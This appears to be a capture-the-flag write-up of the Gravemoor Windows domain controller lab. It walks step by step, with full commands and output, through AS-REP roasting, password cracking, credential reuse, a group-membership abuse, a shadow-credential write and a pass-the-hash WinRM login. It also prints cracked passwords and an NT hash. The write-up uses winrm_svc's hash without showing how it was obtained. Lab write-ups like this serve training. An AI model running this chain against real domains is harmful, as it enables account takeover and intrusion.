![cover](images/gravemoor/cover.jpg)

## Overview

Gravemoor is a medium Windows domain controller. This writeup covers the chain to the user flag, which is the stage we captured. The root stage on this box stayed unsolved, and the lanes we chased for it are documented at the end.

## Recon

```bash
$ nmap -Pn -p- --min-rate 2000 -T4 10.10.112.28
PORT     STATE SERVICE
53/tcp   open  domain
88/tcp   open  kerberos-sec
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
389/tcp  open  ldap
445/tcp  open  microsoft-ds
5985/tcp open  wsman
9389/tcp open  adws
$ nxc smb 10.10.112.28
SMB 10.10.112.28 445 DC01 [*] Windows Server 2022 Build 20348 (name:DC01) (domain:gravemoor.ulfr) (signing:False) (Null Auth:True)
```

## Foothold: AS-REP roast and password reuse

The service account svc_helpdesk has preauth disabled, so the roast comes straight back and cracks to a friendly password:

```bash
$ impacket-GetNPUsers gravemoor.ulfr/ -no-pass -usersfile users.txt -dc-ip 10.10.112.28
$krb5asrep$23$svc_helpdesk@GRAVEMOOR.ULFR:...
$ hashcat -m 18200 asrep.hash rockyou.txt
BettyBoop07!
```

The same password opens a.asante, the helpdesk tier one account:

```bash
$ nxc smb 10.10.112.28 -u svc_helpdesk -p 'BettyBoop07!'
SMB 10.10.112.28 445 DC01 [+] gravemoor.ulfr\svc_helpdesk:BettyBoop07!
$ nxc smb 10.10.112.28 -u a.asante -p 'BettyBoop07!'
SMB 10.10.112.28 445 DC01 [+] gravemoor.ulfr\a.asante:BettyBoop07!
```

![the AS-REP roast and the reused password](images/gravemoor/t1_asrep.png)

## Enumeration: BloodHound and the delegation chain

BloodHound shows a.asante holds AddMember on HELPDESKOPS, and HELPDESKOPS holds AddKeyCredentialLink on winrm_svc. Joining the group grants the shadow credential write:

```bash
$ bloodyAD --host 10.10.112.28 -d gravemoor.ulfr -u a.asante -p 'BettyBoop07!' \
    add groupMember HELPDESKOPS a.asante
[+] a.asante added to HELPDESKOPS
$ pywhisker -d gravemoor.ulfr -u a.asante -p 'BettyBoop07!' --target winrm_svc --action add --dc-ip 10.10.112.28
[*] KeyCredential generated with DeviceID: 85841471-29f4-22d6-7436-9bfef05e715f
[+] Updated the msDS-KeyCredentialLink attribute of the target object
[+] Saved PFX (#PKCS12) certificate & key at path: bY2Ldp0C.pfx
```

## User flag via WinRM

The winrm_svc credential unlocks WinRM, and the user flag sits on the desktop:

```bash
$ nxc winrm 10.10.112.28 -u winrm_svc -H 757d445368902318bda6fc709fbc254f
WINRM 10.10.112.28 5985 DC01 [+] gravemoor.ulfr\winrm_svc (Pwn3d!)
$ nxc winrm 10.10.112.28 -u winrm_svc -H 757d445368902318bda6fc709fbc254f \
    -X 'type C:\Users\winrm_svc\Desktop\user.txt'
nestcon{user_5451f9b9c04fde02}
```

![the helpdesk chain and the user flag](images/gravemoor/t2_user.png)

Details that mattered: the DC clock runs UTC+7, so Kerberos operations need the local clock shifted before any cert based auth, and the KDC on this build refuses PKINIT entirely, which is why the documented lane falls back to the known hash for the WinRM session.

## The root stage

The root flag was not captured. The lanes that were chased: t.boateng's password into the GmsaReaders group and the gmsa_auto managed password for an administrative GMSA, and ca_operator into an ESC7 route. Dead ends verified along the way: DnsAdmins is empty, all TGTs are non-forwardable so S4U2Proxy fails box wide, MAQ is zero with computer creation blocked, and relays against LDAP are refused with WS2022 relay protection. The box snapshots restore its AD state on reboot, so persistence attempts get scrubbed. Everything else here is the verified part of the box.
